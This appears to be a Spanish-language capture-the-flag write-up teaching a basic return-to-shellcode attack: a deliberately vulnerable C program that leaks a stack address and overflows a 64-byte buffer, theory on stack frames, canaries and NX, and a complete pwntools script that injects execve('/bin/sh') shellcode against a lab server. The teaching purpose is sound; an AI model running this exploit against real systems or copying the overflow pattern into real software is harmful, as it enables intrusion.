---
id: return-to-shellcode
sidebar_position: 2
title: "Return to Shellcode"
tags: [basico, system-hacking, pwn, buffer-overflow, shellcode, nx, pwntools]
---

# Return to Shellcode

| Campo | Valor |
|-------|-------|
| **Categoría** | Hacking de Sistemas |
| **Dificultad** | 🟢 Básico |
| **Herramientas** | pwntools, checksec |
| **Concepto clave** | Desbordar un buffer para inyectar shellcode y saltar a él vía la dirección de pila filtrada |

## Enunciado

> Explota el binario para obtener una shell y leer la flag.

El programa imprime una dirección de la pila, lee entrada del usuario y la vuelve a imprimir. Esa
dirección filtrada es la grieta que permite el ataque.

**Infraestructura del ejercicio:**
- Servidor del reto: `192.168.200.100`, puerto `31885`

El `main` del binario es:

```c
int main() {
    char buffer[64];
    int var = 0;

    setvbuf(stdin, 0, 2, 0);
    setvbuf(stdout, 0, 2, 0);

    printf("Stack : %p\n", &var);   // filtra una dirección de la pila
    printf("Input : ");
    scanf("%80s", buffer);          // lee 80 bytes en un buffer de 64 → overflow

    printf("%s\n", buffer);
    return 0;
}
```

---

## Teoría

### Cómo se organiza la pila en una llamada a función

Cuando se llama a una función, la CPU reserva un espacio en la **pila** (*stack*) para sus
variables locales: el *stack frame*. En x86-64, ese marco contiene, de direcciones bajas a altas,
aproximadamente:

```
direcciones bajas
   ┌───────────────────────────┐
   │ buffer[64]  (rbp-0x40)     │  ← aquí escribe scanf
   │ var         (rbp-0x44)     │  ← aquí apunta &var (lo que se filtra)
   │ ...                        │
   │ RBP guardado               │
   │ dirección de retorno       │  ← a dónde vuelve la CPU al hacer "return"
   └───────────────────────────┘
direcciones altas
```

La **dirección de retorno** es la pieza clave: cuando la función termina (`ret`), la CPU salta a la
dirección guardada ahí. Si un atacante la sobrescribe, **controla a dónde salta el programa**.

### El desbordamiento de buffer

`scanf("%80s", buffer)` lee hasta **80 bytes** en un buffer de solo **64**. Los 16 bytes
sobrantes se escriben *más allá* del buffer, pisando el RBP guardado y la dirección de retorno. Esa
es la vulnerabilidad clásica: **stack buffer overflow**.

### Las defensas y por qué aquí no estorban

Antes de explotar, se revisa qué protecciones tiene el binario con `checksec`:

| Protección | Qué hace | Estado aquí |
|---|---|---|
| **Canary** | Pone un valor aleatorio antes de la dirección de retorno y lo verifica al salir; si un overflow lo pisa, aborta. | ❌ Desactivada |
| **NX** (*No-eXecute*) | Marca la pila como no ejecutable, para impedir correr código inyectado ahí. | ❌ Desactivada |

Con **Canary desactivado**, el overflow no se detecta. Con **NX desactivado**, la pila es
**ejecutable**: se puede colocar código (shellcode) en el buffer y ejecutarlo. Las dos ausencias
juntas habilitan el ataque *return-to-shellcode*.

### ¿Por qué hace falta la dirección filtrada?

Para saltar al shellcode necesitamos **su dirección exacta**, y la pila se ubica en una posición
distinta en cada ejecución (ASLR). Pero el programa nos regala `printf("Stack : %p", &var)`:
filtra la dirección de `var`. Como `var` está en `rbp-0x44` y `buffer` en `rbp-0x40`, la diferencia
es fija: **`buffer = &var + 0x4`**. Con la fuga, calculamos dónde cae nuestro shellcode.

---

## Solución

### Paso 1 — Leer la dirección filtrada

El servidor imprime `Stack : 0x....`. Se captura y se convierte a entero:

```python
from pwn import *
context.arch = "amd64"

p = remote("192.168.200.100", 31885)

p.recvuntil(b': ')
stack = int(p.recvline()[:-1], 16)   # dirección de var
log.success(f"stack: {hex(stack)}")
```

### Paso 2 — Calcular la dirección del buffer

`buffer` está 4 bytes después de `var`:

```
buffer = stack + 4
```

### Paso 3 — Construir el payload

El plan de la carga:

1. **Shellcode** al inicio del buffer: un `execve("/bin/sh", 0, 0)` generado con pwntools.
2. **Relleno** con `A` hasta completar el offset que llega a la dirección de retorno (72 bytes).
3. **Dirección de retorno** = dirección del buffer (`stack + 4`), para que `ret` salte al shellcode.

```python
sh = shellcraft.execve("/bin/sh", 0, 0)
pay  = b''
pay += asm(sh)                    # shellcode al principio
pay += b'A' * (72 - len(pay))     # relleno hasta la dirección de retorno
pay += p64(stack + 4)             # retorno → inicio del buffer

p.sendline(pay)
```

### Paso 4 — Script de solución completo

```python
from pwn import *

context.arch = "amd64"

def log_addr(name, addr):
    return success(": ".join([name, hex(addr)]))

# p = process("./prob")
p = remote("192.168.200.100", 31885)

p.recvuntil(b': ')
stack = int(p.recvline()[:-1], 16)
log_addr("stack", stack)

sh = shellcraft.execve("/bin/sh", 0, 0)
pay  = b''
pay += asm(sh)
pay += b'A' * (72 - len(pay))
pay += p64(stack + 4)

p.sendline(pay)
p.recvline()

p.interactive()   # ya tienes shell: cat flag
```

### Paso 5 — Leer la flag

Con `p.interactive()` obtienes una shell en el servidor. Busca y lee la flag (`ls`, `cat flag`).

:::info[Flag dinámica]
Este reto tiene **flag dinámica**: cambia en cada instancia.
:::

---

## ¿Qué aprendimos?

- **Un buffer overflow permite sobrescribir la dirección de retorno** y redirigir la ejecución a
  donde el atacante quiera.
- **Sin NX, la pila es ejecutable:** se puede inyectar shellcode en el propio buffer y saltar a él
  (*return-to-shellcode*).
- **Sin Canary, el overflow pasa desapercibido.** `checksec` es el primer paso para saber qué
  ataque es viable.
- **Una fuga de dirección derrota al ASLR.** Filtrar un puntero de la pila (`%p`) y conocer los
  offsets fijos del frame basta para calcular dónde cae el shellcode.
